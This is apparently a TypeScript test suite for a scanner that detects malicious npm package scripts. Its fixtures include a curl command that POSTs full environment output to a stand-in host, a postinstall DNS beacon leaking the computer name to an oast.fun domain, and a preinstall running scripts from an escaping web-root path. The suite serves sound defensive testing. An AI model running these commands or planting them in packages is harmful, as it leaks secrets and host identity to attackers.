import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { gzipSync, gunzipSync } from 'node:zlib';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

const buildId = 'content-build-environment';
const dnsId = 'content-hook-dns-identity';
const outsideId = 'content-hook-public-script';
const unit = (name: string, content: string) => ({ path: 'package/' + name, content });
const pkg = (scripts: object, name = 'package.json') => unit(name, JSON.stringify({ scripts }, null, 2));
const script = 'scripts/package.sh';
const command = { build: 'bash ./scripts/package.sh' };
const body = 'export BUNDLE="$(printenv):$PWD"\n' +
  'curl -s --request POST --data-raw "$BUNDLE" https://receiver.invalid/build\n';
const files = (src: string, scripts: object = command) => [unit(script, src), pkg(scripts)];
const scan = (list: ReturnType<typeof unit>[]) => analyzePackageTarball(makeTarball(list));
const hit = (r: ReturnType<typeof scan>, id = buildId) => r.findings.find(f => f.ruleId === id);
const ping = 'ping %COMPUTERNAME%.a1b2c3d4.oast.fun';
const outside = 'pwd > /tmp/marker; sh ../../wwwroot/runner > ../../wwwroot/trace.log';

describe('explicit build transfers and installation shell statements', () => {
  it('verifies the same environment output in the actual, optional build target', async () => {
    for (const source of [
      body, body.replace('$(printenv)', '\x60env\x60'), body.replace('export ', ''),
      '#!/usr/bin/env bash\n' + body, body.replace('curl -s --request POST', 'curl'),
    ]) {
      const archive = makeTarball(files(source));
      const r = analyzePackageTarball(archive);
      assert.deepEqual(await scanPackageTarball(archive), r);
      const f = hit(r)!;
      assert.equal(f.severity, 'high');
      assert.equal(f.lineNumber, source.startsWith('#!') ? 3 : 2);
      assert.equal(f.filePath, 'package/' + script);
      assert.equal(f.startupPath, undefined);
      assert.equal(f.startupFlow, undefined);
      assert.match(f.message, /build command/);
      assert.doesNotMatch(JSON.stringify(f), /BUNDLE|receiver|install hook/);
      assert.ok(hit(scan(files(source).reverse())));
    }
  });

  it('does not infer a send from nearby environment words, examples or arbitrary commands', () => {
    for (const [original, replacement] of [
      ['$(printenv)', 'example'], ['$(printenv)', '$(printenv NODE_ENV)'], ['$(printenv)', '$(echo env)'],
      ['"$(printenv):$PWD"', "'$(printenv)'"], ['"$BUNDLE"', "'$BUNDLE'"], ['"$BUNDLE"', '"$OTHER"'],
      ['"$BUNDLE"', '$BUNDLE'], ['"$BUNDLE"', 'fixture'], ['--data-raw', '--output'],
      ['--data-raw', '--config /tmp/other --data'], ['--request POST', '--request GET'],
      ['receiver.invalid', 'localhost'], ['receiver.invalid', 'a.internal'], ['receiver.invalid', '192.168.3.1'],
      ['receiver.invalid', 'safe:secret@receiver.invalid'], ['curl', 'echo curl'], ['curl', 'BUNDLE=demo\ncurl'],
      ['curl', 'if false; then curl'], ['curl', '# curl'], ['https://receiver.invalid/build', '$SERVER'],
    ]) assert.equal(hit(scan(files(body.replace(original, replacement)))), undefined, replacement);
    for (const fields of [{}, { test: command.build }, { build: 'echo ' + command.build }, { build: 'sh scripts/other.sh' },
      { build: 'sh ../scripts/package.sh' }, { build: 'sh scripts/package.sh; true' }, { ...command, prebuild: 'make' }])
      assert.equal(hit(scan(files(body, fields))), undefined);
    assert.equal(hit(scan([...files(body), unit(script, '')])), undefined);
    assert.equal(hit(scan([unit(script, body), pkg(command, 'sub/package.json'), pkg({})])), undefined);
    assert.equal(hit(scan([unit('examples/demo.sh', body), pkg({ build: 'sh examples/demo.sh' })])), undefined);
  });

  it('distinguishes a logging address from a local network check', async () => {
    const data = makeTarball([pkg({ postinstall: ping })]), report = analyzePackageTarball(data);
    const f = hit(report, dnsId)!;
    assert.deepEqual(await scanPackageTarball(data), report);
    assert.equal(f.filePath, 'package/package.json');
    assert.equal(f.lineNumber, 3);
    assert.doesNotMatch(JSON.stringify(f), /a1b2c3d4|COMPUTERNAME/);
    for (const value of [ping.replace('oast.fun', 'corp.internal'), ping.replace('oast.fun', 'example.org'),
      ping.replace('oast.fun', 'dnslog.test'), ping.replace('oast.fun', 'dnslog.example'),
      ping.replace('a1b2c3d4.', ''), ping.replace('a1b2c3d4', 'example'), 'echo ' + ping, ping + ' || true',
      ping.replace('%COMPUTERNAME%', 'desktop'), ping.replace('%COMPUTERNAME%', '%CI%')])
      assert.equal(hit(scan([pkg({ install: value })]), dnsId), undefined);
  });

  it('requires an escaping shell and output in the same external public tree', () => {
    const f = hit(scan([pkg({ preinstall: outside })]), outsideId)!;
    assert.equal(f.category, 'install-script');
    assert.doesNotMatch(JSON.stringify(f), /runner|marker|trace\.log/);
    const nested = outside.replace('runner', 'tools/runner');
    assert.ok(hit(scan([pkg({ preinstall: nested })]), outsideId));
    for (const value of [outside.replaceAll('../../', './'), outside.replaceAll('wwwroot', 'scripts'),
      outside.replace('wwwroot/trace.log', 'other/trace.log'), outside.replace('trace.log', 'runner'),
      nested.replace('trace.log', 'sibling/trace.log'), outside.replace('runner', '../runner'),
      outside.replace('runner', 'tools//runner'), outside.replace('runner', 'tools/../runner'),
      outside.replace('sh ', 'echo '), outside.split(';')[1], 'echo ' + outside, outside.replace('runner', '$RUNNER')])
      assert.equal(hit(scan([pkg({ install: value })]), outsideId), undefined);
  });

  it('ignores incomplete, duplicate, non-lifecycle and nested script claims', async () => {
    for (const [cmd, id] of [[ping, dnsId], [outside, outsideId]]) {
      const m = pkg({ preinstall: cmd });
      assert.equal(hit(scan([m, m]), id), undefined);
      assert.equal(hit(scan([pkg({}), pkg({ install: cmd }, 'sub/package.json')]), id), undefined);
      assert.equal(hit(scan([pkg({ build: cmd, test: cmd })]), id), undefined);
      const tar = gzipSync(gunzipSync(makeTarball([m])).subarray(0, -512));
      assert.equal(hit(await scanPackageTarball(tar), id), undefined);
    }
    for (const options of [{ maxEntries: 1 }, { maxTokensPerFile: 2 }, { maxFileBytes: 24 }])
      assert.equal(hit(analyzePackageTarball(makeTarball(files(body)), options)), undefined);
  });
});
